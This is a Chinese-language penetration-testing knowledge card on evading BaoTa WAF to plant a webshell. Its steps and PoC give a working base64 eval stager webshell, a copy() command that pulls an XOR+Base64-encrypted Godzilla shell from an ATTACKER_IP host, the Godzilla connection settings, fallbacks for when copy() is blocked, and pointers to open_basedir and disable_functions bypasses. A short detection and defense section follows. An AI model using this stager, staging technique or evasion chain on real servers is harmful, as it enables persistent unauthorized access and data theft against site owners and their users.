---
id: web-php-rce-bt-waf-copy-remote-godzilla-encoded-shell
title: 宝塔 WAF 拦截明文 WebShell 时：base64 eval 中转 + copy() 让服务器端远程拉取哥斯拉 PHP_EVAL_XOR_BASE64 马，加密流量继续绕过 WAF
type: scenario
domain: web
path: web/php/rce
technique: bt-waf-copy-remote-encrypted-webshell-staging
aliases:
- 宝塔 WAF 绕过写马
- copy 远程下载哥斯拉马
- PHP_EVAL_XOR_BASE64 过 WAF
- 加密器绕过宝塔 WAF
- 服务器端拉取 webshell
tags:
- php
- webshell
- godzilla
- waf-bypass
- bt-waf
- copy
- encoded-traffic
- staging
- evasion
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:45:13+08:00'
  notes: 已对照原文与14张图核对：base64 eval 中转马、copy('http://xxxx/g.php','/www/wwwroot/xxx.com/g.php')、哥斯拉 Shell Setting（PhpDynamicPayload+PHP_EVAL_XOR_BASE64、密码/密钥 yanshu、Success，图06）均与原文一致；PHP_EVAL_XOR_BASE64 外层 eval(base64_decode(strrev(urldecode(...)))) 与库内已 verified 的 defense-forensics-godzilla-php-webshell-traffic-decode 描述一致；open_basedir(图05)与 disable_functions/php-fpm socket(图09/10/11/12/13/14) 仅作为关联背景且链接目标均存在。confidence medium 合理（copy 过 WAF 的『仅查入站』为作者未明说的原理解释，卡片已注明）。未验证点：未本地复现；原文省略初始 shell 写入过程；frontmatter 无 sources/source_url。
---

## 一句话结论

目标站点由宝塔 WAF 防护、直接写入/上传明文 WebShell 会被拦截时，可先用极简的 `<?php @eval(base64_decode($_POST['yanshu']));?>` 等 base64 解码马作为中转（命令以 base64 传入），再在已获得的 PHP 代码执行里调用 `copy('http://攻击机/g.php','/www/wwwroot/<站点>/g.php')`，让受保护服务器**主动出站**从攻击机拉取哥斯拉生成的 `PHP_EVAL_XOR_BASE64` 加密马；明文恶意文件不经过 WAF 入站检查，后续哥斯拉的命令/文件/数据库流量也被 XOR+Base64 包装，从而在宝塔 WAF 下稳定管理 WebShell。

## 原理

- **WAF 的检查面是入站请求**：宝塔 WAF 对发往站点的 HTTP 请求做 URL/正文/上传内容的特征匹配。直接上传含 `eval`、`assert`、`system` 或明显恶意代码的 PHP 文件会被拦截；而 `copy('http://...','...php')` 只是一句普通的 PHP 文件操作，恶意内容由目标服务器在**出站**请求中从攻击机获取，WAF 不在该链路上。
- **中转马降低入站特征**：`@eval(base64_decode($_POST['yanshu']))` 的落盘内容不含明文命令，实际命令在 POST 体内再做 base64 编码，躲开对 `system`/`whoami` 等关键字的匹配；它只用于执行 copy 或其它单步操作。
- **哥斯拉马 + PHP_EVAL_XOR_BASE64**：Godzilla 生成的 PHP 马把请求参数以 `eval(base64_decode(strrev(urldecode(...))))` 等表达式包装，载荷本体经 XOR（`(i+1)&15`）+ Base64，命令、模块名、文件路径都在密文中；连接后的请求/响应没有明文 Webshell 特征，WAF 难以按内容签名拦截。原文用 `PhpDynamicPayload + PHP_EVAL_XOR_BASE64`，密码/密钥 `yanshu`，测试连接返回 Success。
- **为什么成立**：防护只覆盖「客户端 → WAF → 服务器」这一条路径，未限制「服务器 → 互联网」的出站请求，也未对落盘文件做内容检测；攻击者把恶意载荷的传输方向反转即可绕过。前提是目标 PHP 允许 `copy()` 访问远程 URL（`allow_url_fopen` 开启，默认开启）。

## 触发条件

- 已获得目标任意 PHP 代码执行（本文为 Discuz 站点通过外部发卡网通杀脚本写入初始 shell，具体过程原文省略）；
- 目标由宝塔 WAF 防护，直接上传明文 WebShell 会被拦截；
- `allow_url_fopen=On`（`copy()` 可读 http://），PHP 进程可出站访问攻击机 HTTP 服务；
- 攻击机可提供哥斯拉生成的 shell 文件（`g.php`），且 Godzilla 客户端使用的密码/密钥/加密器与服务端一致；
- Web 目录可写（或 copy 目标路径可写）。

## 利用步骤

1. 先用最简形态落一个中转 shell，例如 `<?php @eval(base64_decode($_POST['yanshu']));?>`，请求体中的 PHP 代码做 base64 编码后放入 `yanshu`，降低 WAF 关键字命中。
2. 在攻击机用 Godzilla `GenerateShell` 生成 `g.php`：有效载荷选 `PhpDynamicPayload`，加密器选 `PHP_EVAL_XOR_BASE64`，设置密码与密钥（原文均为 `yanshu`）。
3. 通过中转 shell 执行：`copy('http://<攻击机>/g.php','/www/wwwroot/<站点>/g.php');`，让服务器出站下载加密马到 Web 目录。
4. Godzilla `Shell Setting` 填目标 URL、密码、密钥，加密器选 `PHP_EVAL_XOR_BASE64`，测试连接返回 Success 后用文件管理/数据库管理/命令模块操作；原文随后还用 ByPassOpenBasedir、PAttackFPM/FPMBypass 模块继续绕过 `open_basedir` 与 `disable_functions`（见关联卡）。
5. 若 WAF 连 `copy` 也拦截，可换 `file_get_contents`+`file_put_contents`、`fopen` 流复制，或分块 base64 落地，思路相同。

## PoC

中转 shell：

```php
<?php @eval(base64_decode($_POST['yanshu']));?>
```

服务器端拉取（通过中转 shell 或已有 RCE 执行，命令可再 base64 编码传入）：

```php
copy('http://ATTACKER_IP/g.php', '/www/wwwroot/TARGET/g.php');
```

Godzilla 连接参数（原文截图）：URL 指向 `g.php`，密码 `yanshu`，密钥 `yanshu`，有效载荷 `PhpDynamicPayload`，加密器 `PHP_EVAL_XOR_BASE64`，测试连接显示 `Success!`。

## 变体与关联

- **open_basedir 绕过**：原文接着用 `ini_set('open_basedir','..')` + `chdir()` 链放宽限制并 `scandir('/www/wwwroot')` 查看旁站；通用手法见 [[web-php-open-basedir-bypass-classic-methods]]，宝塔 `.user.ini` 覆盖变体见 [[web-php-open-basedir-bypass-user-ini-override]]。
- **disable_functions 绕过**：原文用 Godzilla 的 PAttackFPM/FPMBypass 模块连接 `/tmp/php-cgi-56.sock` 执行命令；同类 FastCGI 加载恶意扩展手法见 [[web-php-rce-fastcgi-php-admin-value-extension-so]]，主机层 socket 劫持见 [[pentest-privilege-escalation-php-fpm-world-writable-socket]]。
- **哥斯拉加密器的其它绕过面**：静态查杀（Defender/D盾等）见 [[web-php-rce-godzilla-default-php-xor-base64-encoder-defender-bypass]]、[[web-php-rce-godzilla-xor-base64-multiversion-scanner-bypass]]；本条差异是「宝塔 WAF + copy 出站拉马」的入站绕过路径。

## 检测与防御

- **出站限制**：Web 服务器不应能任意访问互联网；限制 `allow_url_fopen`/`allow_url_include`，在 WAF/主机层拦截 PHP 进程对可疑域名的 HTTP 请求，监控 Web 目录中出现的新 PHP 文件与 `copy`/`file_get_contents` 远程 URL 行为。
- **入站检测**：WAF 规则覆盖 `copy(`、`file_get_contents(`、`fopen(` 等远程 URL 调用与 base64 嵌套 eval；对上传/写入文件做服务端内容检测。
- **流量检测**：哥斯拉 PHP_EVAL_XOR_BASE64 的 `eval(base64_decode(strrev(urldecode(...))))` 外层与 XOR+Base64 载荷可被识别，见 [[defense-forensics-godzilla-php-webshell-traffic-decode]]；结合文件完整性监控与新文件告警。
- **权限**：Web 进程最小权限，Web 目录不可执行不必要的脚本；定期扫描站点目录中的异常 PHP 文件与加密马特征。
